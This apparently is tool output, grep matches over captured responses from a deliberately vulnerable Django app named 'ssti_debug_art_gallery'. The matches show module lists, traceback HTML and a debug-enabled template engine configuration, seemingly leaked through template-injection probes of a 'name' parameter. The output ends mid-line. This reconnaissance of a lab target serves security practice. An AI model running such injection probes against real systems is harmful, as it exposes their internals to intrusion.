/tmp/get3_name_debug.txt:194: &#x27;contextlib&#x27;: &lt;module &#x27;contextlib&#x27; from &#x27;/usr/lib/python3.9/contextlib.py&#x27;&gt;,
/tmp/get3_name_debug.txt:195: &#x27;contextvars&#x27;: &lt;module &#x27;contextvars&#x27; from &#x27;/usr/lib/python3.9/contextvars.py&#x27;&gt;,
/tmp/get3_name_debug.txt:208: &#x27;django.conf.global_settings&#x27;: &lt;module &#x27;django.conf.global_settings&#x27; from &#x27;/usr/local/lib/python3.9/dist-packages/django/conf/global_settings.py&#x27;&gt;,
/tmp/get3_name_debug.txt:247: &#x27;django.contrib.auth.context_processors&#x27;: &lt;module &#x27;django.contrib.auth.context_processors&#x27; from &#x27;/usr/local/lib/python3.9/dist-packages/django/contrib/auth/context_processors.py&#x27;&gt;,
/tmp/get3_name_debug.txt:286: &#x27;django.contrib.messages.context_processors&#x27;: &lt;module &#x27;django.contrib.messages.context_processors&#x27; from &#x27;/usr/local/lib/python3.9/dist-packages/django/contrib/messages/context_processors.py&#x27;&gt;,
/tmp/get3_name_debug.txt:332: &#x27;django.core.checks.database&#x27;: &lt;module &#x27;django.core.checks.database&#x27; from &#x27;/usr/local/lib/python3.9/dist-packages/django/core/checks/database.py&#x27;&gt;,
/tmp/get3_name_debug.txt:492: &#x27;django.template.context&#x27;: &lt;module &#x27;django.template.context&#x27; from &#x27;/usr/local/lib/python3.9/dist-packages/django/template/context.py&#x27;&gt;,
/tmp/get3_name_debug.txt:493: &#x27;django.template.context_processors&#x27;: &lt;module &#x27;django.template.context_processors&#x27; from &#x27;/usr/local/lib/python3.9/dist-packages/django/template/context_processors.py&#x27;&gt;,
/tmp/get3_name_debug.txt:675: &#x27;secrets&#x27;: &lt;module &#x27;secrets&#x27; from &#x27;/usr/lib/python3.9/secrets.py&#x27;&gt;,
/tmp/get3_name_debug.txt:709: &#x27;ssti_debug_art_gallery.settings&#x27;: &lt;module &#x27;ssti_debug_art_gallery.settings&#x27; from &#x27;/app/ssti_debug_art_gallery/settings.py&#x27;&gt;,
/tmp/get3_name_debug.txt:725: &#x27;traceback&#x27;: &lt;module &#x27;traceback&#x27; from &#x27;/usr/lib/python3.9/traceback.py&#x27;&gt;,
/tmp/get3_name_include.txt:48:    ul.traceback { list-style-type:none; color: #222; }
/tmp/get3_name_include.txt:49:    ul.traceback li.cause { word-break: break-word; }
/tmp/get3_name_include.txt:50:    ul.traceback li.frame { padding-bottom:1em; color:#4f4f4f; }
/tmp/get3_name_include.txt:51:    ul.traceback li.user { background-color:#e0e0e0; color:#000 }
/tmp/get3_name_include.txt:52:    div.context { padding:10px 0; overflow:hidden; }
/tmp/get3_name_include.txt:53:    div.context ol { padding-left:30px; margin:0 10px; list-style-position: inside; }
/tmp/get3_name_include.txt:54:    div.context ol li { font-family:monospace; white-space:pre; color:#777; cursor:pointer; padding-left: 2px; }
/tmp/get3_name_include.txt:55:    div.context ol li pre { display:inline; }
/tmp/get3_name_include.txt:56:    div.context ol.context-line li { color:#464646; background-color:#dfdfdf; padding: 3px 2px; }
/tmp/get3_name_include.txt:57:    div.context ol.context-line li span { position:absolute; right:32px; }
/tmp/get3_name_include.txt:58:    .user div.context ol.context-line li { background-color:#bbb; color:#000; }
/tmp/get3_name_include.txt:59:    .user div.context ol li { color:#666; }
/tmp/get3_name_include.txt:70:    #traceback { background:#eee; }
/tmp/get3_name_include.txt:91:      hideAll(document.querySelectorAll('ol.pre-context'));
/tmp/get3_name_include.txt:92:      hideAll(document.querySelectorAll('ol.post-context'));
/tmp/get3_name_include.txt:108:      toggle('browserTraceback', 'pastebinTraceback');
/tmp/get3_name_include.txt:288:<div id="traceback">
/tmp/get3_name_include.txt:289:  <h2>Traceback <span class="commands"><a href="#" onclick="return switchPastebinFriendly(this);">
/tmp/get3_name_include.txt:292:  <div id="browserTraceback">
/tmp/get3_name_include.txt:293:    <ul class="traceback">
/tmp/get3_name_include.txt:302:            <div class="context" id="c140028270875712">
/tmp/get3_name_include.txt:304:                <ol start="54" class="pre-context" id="pre140028270875712">
/tmp/get3_name_include.txt:310:                  <li onclick="toggle('pre140028270875712', 'post140028270875712')"><pre>    def render(self, context=None, request=None):</pre></li>
/tmp/get3_name_include.txt:312:                  <li onclick="toggle('pre140028270875712', 'post140028270875712')"><pre>        context = make_context(</pre></li>
/tmp/get3_name_include.txt:314:                  <li onclick="toggle('pre140028270875712', 'post140028270875712')"><pre>            context, request, autoescape=self.backend.engine.autoescape</pre></li>
/tmp/get3_name_include.txt:322:              <ol start="61" class="context-line">
/tmp/get3_name_include.txt:323:                <li onclick="toggle('pre140028270875712', 'post140028270875712')"><pre>            return self.template.render(context)</pre> <span>…</span></li>
/tmp/get3_name_include.txt:326:                <ol start='62' class="post-context" id="post140028270875712">
/tmp/get3_name_include.txt:360:                    <td>context</td>
/tmp/get3_name_include.txt:387:            <div class="context" id="c140028360489664">
/tmp/get3_name_include.txt:389:                <ol start="168" class="pre-context" id="pre140028360489664">
/tmp/get3_name_include.txt:393:                  <li onclick="toggle('pre140028360489664', 'post140028360489664')"><pre>    def render(self, context):</pre></li>
/tmp/get3_name_include.txt:397:                  <li onclick="toggle('pre140028360489664', 'post140028360489664')"><pre>        with context.render_context.push_state(self):</pre></li>
/tmp/get3_name_include.txt:399:                  <li onclick="toggle('pre140028360489664', 'post140028360489664')"><pre>            if context.template is None:</pre></li>
/tmp/get3_name_include.txt:401:                  <li onclick="toggle('pre140028360489664', 'post140028360489664')"><pre>                with context.bind_template(self):</pre></li>
/tmp/get3_name_include.txt:403:                  <li onclick="toggle('pre140028360489664', 'post140028360489664')"><pre>                    context.template_name = self.name</pre></li>
/tmp/get3_name_include.txt:407:              <ol start="175" class="context-line">
/tmp/get3_name_include.txt:408:                <li onclick="toggle('pre140028360489664', 'post140028360489664')"><pre>                    return self._render(context)</pre> <span>…</span></li>
/tmp/get3_name_include.txt:411:                <ol start='176' class="post-context" id="post140028360489664">
/tmp/get3_name_include.txt:415:                  <li onclick="toggle('pre140028360489664', 'post140028360489664')"><pre>                return self._render(context)</pre></li>
/tmp/get3_name_include.txt:445:                    <td>context</td>
/tmp/get3_name_include.txt:467:            <div class="context" id="c140028360487232">
/tmp/get3_name_include.txt:469:                <ol start="160" class="pre-context" id="pre140028360487232">
/tmp/get3_name_include.txt:483:                  <li onclick="toggle('pre140028360487232', 'post140028360487232')"><pre>    def _render(self, context):</pre></li>
/tmp/get3_name_include.txt:487:              <ol start="167" class="context-line">
/tmp/get3_name_include.txt:488:                <li onclick="toggle('pre140028360487232', 'post140028360487232')"><pre>        return self.nodelist.render(context)</pre> <span>…</span></li>
/tmp/get3_name_include.txt:491:                <ol start='168' class="post-context" id="post140028360487232">
/tmp/get3_name_include.txt:495:                  <li onclick="toggle('pre140028360487232', 'post140028360487232')"><pre>    def render(self, context):</pre></li>
/tmp/get3_name_include.txt:499:                  <li onclick="toggle('pre140028360487232', 'post140028360487232')"><pre>        with context.render_context.push_state(self):</pre></li>
/tmp/get3_name_include.txt:501:                  <li onclick="toggle('pre140028360487232', 'post140028360487232')"><pre>            if context.template is None:</pre></li>
/tmp/get3_name_include.txt:503:                  <li onclick="toggle('pre140028360487232', 'post140028360487232')"><pre>                with context.bind_template(self):</pre></li>
/tmp/get3_name_include.txt:525:                    <td>context</td>
/tmp/get3_name_include.txt:547:            <div class="context" id="c140028360487872">
/tmp/get3_name_include.txt:549:                <ol start="998" class="pre-context" id="pre140028360487872">
/tmp/get3_name_include.txt:563:                  <li onclick="toggle('pre140028360487872', 'post140028360487872')"><pre>    def render(self, context):</pre></li>
/tmp/get3_name_include.txt:567:              <ol start="1005" class="context-line">
/tmp/get3_name_include.txt:568:                <li onclick="toggle('pre140028360487872', 'post140028360487872')"><pre>        return SafeString(&quot;&quot;.join([node.render_annotated(context) for node in self]))</pre> <span>…</span></li>
/tmp/get3_name_include.txt:571:                <ol start='1006' class="post-context" id="post140028360487872">
/tmp/get3_name_include.txt:605:                    <td>context</td>
/tmp/get3_name_include.txt:631:            <div class="context" id="c140028360490496">
/tmp/get3_name_include.txt:633:                <ol start="998" class="pre-context" id="pre140028360490496">
/tmp/get3_name_include.txt:647:                  <li onclick="toggle('pre140028360490496', 'post140028360490496')"><pre>    def render(self, context):</pre></li>
/tmp/get3_name_include.txt:651:              <ol start="1005" class="context-line">
/tmp/get3_name_include.txt:652:                <li onclick="toggle('pre140028360490496', 'post140028360490496')"><pre>        return SafeString(&quot;&quot;.join([node.render_annotated(context) for node in self]))</pre> <span>…</span></li>
/tmp/get3_name_include.txt:655:                <ol start='1006' class="post-context" id="post140028360490496">
/tmp/get3_name_include.txt:694:                    <td>context</td>
/tmp/get3_name_include.txt:716:            <div class="context" id="c140028360488000">
/tmp/get3_name_include.txt:718:                <ol start="959" class="pre-context" id="pre140028360488000">
/tmp/get3_name_include.txt:724:                  <li onclick="toggle('pre140028360488000', 'post140028360488000')"><pre>        rendering, the exception is annotated with contextual line information</pre></li>
/tmp/get3_name_include.txt:736:              <ol start="966" class="context-line">
/tmp/get3_name_include.txt:737:                <li onclick="toggle('pre140028360488000', 'post140028360488000')"><pre>            return self.render(context)</pre> <span>…</span></li>
/tmp/get3_name_include.txt:740:                <ol start='967' class="post-context" id="post140028360488000">
/tmp/get3_name_include.txt:744:                  <li onclick="toggle('pre140028360488000', 'post140028360488000')"><pre>            if context.template.engine.debug:</pre></li>
/tmp/get3_name_include.txt:774:                    <td>context</td>
/tmp/get3_name_include.txt:796:            <div class="context" id="c140028271026560">
/tmp/get3_name_include.txt:798:                <ol start="190" class="pre-context" id="pre140028271026560">
/tmp/get3_name_include.txt:808:                  <li onclick="toggle('pre140028271026560', 'post140028271026560')"><pre>            cache = context.render_context.dicts[0].setdefault(self, {})</pre></li>
/tmp/get3_name_include.txt:816:              <ol start="197" class="context-line">
/tmp/get3_name_include.txt:817:                <li onclick="toggle('pre140028271026560', 'post140028271026560')"><pre>                template = context.template.engine.select_template(template_name)</pre> <span>…</span></li>
/tmp/get3_name_include.txt:820:                <ol start='198' class="post-context" id="post140028271026560">
/tmp/get3_name_include.txt:832:                  <li onclick="toggle('pre140028271026560', 'post140028271026560')"><pre>            name: var.resolve(context) for name, var in self.extra_context.items()</pre></li>
/tmp/get3_name_include.txt:859:                    <td>context</td>
/tmp/get3_name_include.txt:891:            <div class="context" id="c140028360427776">
/tmp/get3_name_include.txt:893:                <ol start="205" class="pre-context" id="pre140028360427776">
/tmp/get3_name_include.txt:911:              <ol start="212" class="context-line">
/tmp/get3_name_include.txt:939:                    <td class="code"><pre>&lt;Engine: dirs=[&#x27;/app/templates&#x27;, &#x27;/app/accounts/templates&#x27;] app_dirs=True context_processors=[&#x27;django.template.context_processors.debug&#x27;, &#x27;django.template.context_processors.request&#x27;, &#x27;django.contrib.auth.context_processors.auth&#x27;, &#x27;django.contrib.messages.context_processors.messages&#x27;] debug=True loaders=[(&#x27;django.template.loaders.cached.Loader&#x27;, [&#x27;django.template.loaders.filesystem.Loader&#x27;, &#x27;django.template.loaders.app_directories.Loader&#x27;])] string_if_invalid=&#x27;&#x27; file_charset=&#x27;utf-8&#x27; libraries={&#x27;cache&#x27;: &#x27;django.templatetags.cache&#x27;, &#x27;i18n&#x27;: &#x27;django.templatetags.i18n&#x27;, &#x27;l10n&#x27;: &#x27;django.templatetags.l10n&#x27;, &#x27;static&#x27;: &#x27;django.templatetags.static&#x27;, &#x27;tz&#x27;: &#x27;django.templatetags.tz&#x27;, &#x27;admin_list&#x27;: &#x27;django.contrib.admin.templatetags.admin_list&#x27;, &#x27;admin_modify&#x27;: &#x27;django.contrib.admin.templatetags.admin_modify&#x27;, &#x27;admin_urls&#x27;: &#x27;django.contrib.admin.templatetags.admin_urls&#x27;, &#x27;log&#x27;: &#x27;django.contrib.admin.templatetags.log&#x27;, &#x27;bootstrap4&#x27;: &#x27;bootstrap4.templatetags.bootstrap4&#x27;} builtins=[&#x27;django.template.defaulttags&#x27;, &#x27;django.template.defaultfilters&#x27;, &#x27;django.template.loader_tags&#x27;] autoescape=True&gt;</pre></td>
/tmp/get3_name_include.txt:971:            <div class="context" id="c140028273431168">
/tmp/get3_name_include.txt:973:                <ol start="48" class="pre-context" id="pre140028273431168">
/tmp/get3_name_include.txt:991:              <ol start="55" class="context-line">
/tmp/get3_name_include.txt:995:                <ol start='56' class="post-context" id="post140028273431168">
/tmp/get3_name_include.txt:1056:            <div class="context" id="c140028273434496">
/tmp/get3_name_include.txt:1058:                <ol start="190" class="pre-context" id="pre140028273434496">
/tmp/get3_name_include.txt:1076:              <ol start="197" class="context-line">
/t
[info] Execution completed in 1s
``````````

## STDERR

(empty)
